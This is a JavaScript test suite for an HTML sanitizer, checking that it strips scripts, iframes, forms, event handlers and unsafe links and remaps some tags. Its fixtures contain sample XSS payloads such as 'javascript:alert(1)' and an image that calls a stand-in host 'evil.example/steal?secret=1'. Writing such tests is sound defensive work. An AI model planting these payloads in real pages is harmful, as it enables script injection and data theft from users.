import test from "node:test";
import assert from "node:assert/strict";
import { createRequire } from "node:module";

const require = createRequire(import.meta.url);
const sanitize = require("../src/shared/sanitize.js");

function makeText(value) {
  return { nodeType: 3, nodeValue: value };
}

function makeEl(tagName, attrs = {}, children = []) {
  const attrList = Object.entries(attrs).map(([name, value]) => ({
    name,
    value,
  }));
  return {
    nodeType: 1,
    tagName: tagName.toUpperCase(),
    attributes: attrList,
    childNodes: children,
  };
}

function createFakeDoc() {
  return {
    createTextNode(val) {
      return { type: "text", value: val };
    },
    createElement(tag) {
      const attrs = {};
      const children = [];
      return {
        type: "element",
        tag,
        attrs,
        children,
        setAttribute(k, v) {
          attrs[k] = v;
        },
        appendChild(child) {
          children.push(child);
        },
      };
    },
  };
}

function runSanitize(children) {
  const doc = createFakeDoc();
  const root = {
    children: [],
    appendChild(child) {
      this.children.push(child);
    },
  };
  sanitize.sanitizeNodeChildren({ childNodes: children }, root, doc);
  return root.children;
}

test("drops dangerous elements and their subtrees completely", () => {
  const out = runSanitize([
    makeEl("script", {}, [makeText("alert(1)")]),
    makeEl("style", {}, [makeText("body{display:none}")]),
    makeEl("img", {
      src: "https://evil.example/steal?secret=1",
      onerror: "x()",
    }),
    makeEl("iframe", { src: "https://evil.example" }),
    makeEl("form", { action: "https://evil.example" }, [
      makeEl("input", { type: "password" }),
    ]),
    makeEl("p", { onclick: "alert(1)", style: "color:red" }, [
      makeText("Safe text"),
    ]),
  ]);

  assert.equal(out.length, 1);
  assert.equal(out[0].tag, "p");
  assert.deepEqual(out[0].attrs, {});
  assert.deepEqual(out[0].children, [{ type: "text", value: "Safe text" }]);
});

test("remaps h1/h2 to h3 and i/b to em/strong (avoiding Beer CSS icon font on <i>)", () => {
  const out = runSanitize([
    makeEl("h1", {}, [makeText("Title")]),
    makeEl("p", {}, [
      makeEl("b", {}, [makeText("bold")]),
      makeText(" and "),
      makeEl("i", {}, [makeText("italic")]),
    ]),
  ]);

  assert.equal(out[0].tag, "h3");
  assert.equal(out[1].children[0].tag, "strong");
  assert.equal(out[1].children[2].tag, "em");
});

test("unwraps layout tags like <section> and <div> while keeping safe inner text", () => {
  const out = runSanitize([
    makeEl("section", { class: "evil" }, [
      makeEl("p", {}, [makeText("Kept content")]),
    ]),
  ]);

  assert.equal(out.length, 1);
  assert.equal(out[0].tag, "p");
  assert.equal(out[0].children[0].value, "Kept content");
});

test("allows only safe https/http links with noopener noreferrer and unwraps javascript: links", () => {
  const out = runSanitize([
    makeEl("a", { href: "https://example.com/doc", onclick: "bad()" }, [
      makeText("Good link"),
    ]),
    makeEl("a", { href: "javascript:alert(1)" }, [makeText("Bad link")]),
  ]);

  assert.equal(out.length, 2);
  assert.equal(out[0].tag, "a");
  assert.deepEqual(out[0].attrs, {
    href: "https://example.com/doc",
    target: "_blank",
    rel: "noopener noreferrer",
  });
  assert.deepEqual(out[1], { type: "text", value: "Bad link" });
});

test("preserves validated table attributes and strips unsafe ones", () => {
  const out = runSanitize([
    makeEl("table", { style: "width:9999px" }, [
      makeEl("tr", {}, [
        makeEl("th", { scope: "col", colspan: "2", id: "bad" }, [
          makeText("Header"),
        ]),
        makeEl("td", { rowspan: "999", colspan: "abc" }, [makeText("Cell")]),
      ]),
    ]),
  ]);

  const tr = out[0].children[0];
  assert.deepEqual(tr.children[0].attrs, { colspan: "2", scope: "col" });
  assert.deepEqual(tr.children[1].attrs, {});
});
